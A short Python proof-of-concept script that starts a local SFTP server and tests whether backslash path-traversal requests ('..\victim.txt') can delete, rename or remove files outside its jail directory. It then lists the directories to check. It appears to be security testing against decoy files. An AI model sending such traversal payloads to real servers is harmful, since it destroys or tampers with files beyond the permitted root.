import os, subprocess, sys, time
BASE = os.path.join(os.path.expanduser("~"), "probe"); CDIR = os.path.join(BASE, "client"); CFG = os.path.join(BASE, "cfg")
from lwe_sftp.client import Client
T = [sys.executable, "-m", "lwe_sftp.cli"]
open(os.path.join(BASE, "victim.txt"), "w").write("victim")
open(os.path.join(BASE, "victim2.txt"), "w").write("victim2")
srv = subprocess.Popen(T + ["lsftpd", "-c", CFG, "serve", "-l", "127.0.0.1", "-p", "4423"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
time.sleep(2)
try:
    c = Client("127.0.0.1", 4423, "tester", identity=os.path.join(CDIR, "id_ed25519"), known_hosts=os.path.join(CDIR, "known_hosts"), host_key_policy="accept-new").connect()
    for name, fn in [("remove ..\\victim.txt", lambda: c.remove("..\\victim.txt")),
                     ("rename ..\\victim2.txt -> stolen.txt", lambda: c.rename("..\\victim2.txt", "stolen.txt")),
                     ("rmdir ..\\escaped_dir", lambda: c.rmdir("..\\escaped_dir"))]:
        try:
            fn(); print(name, "-> OK")
        except Exception as e:
            print(name, "->", e)
    c.close()
    print("parent:", sorted(os.listdir(BASE)), " jail:", sorted(os.listdir(os.path.join(BASE, "jail"))))
finally:
    srv.kill()
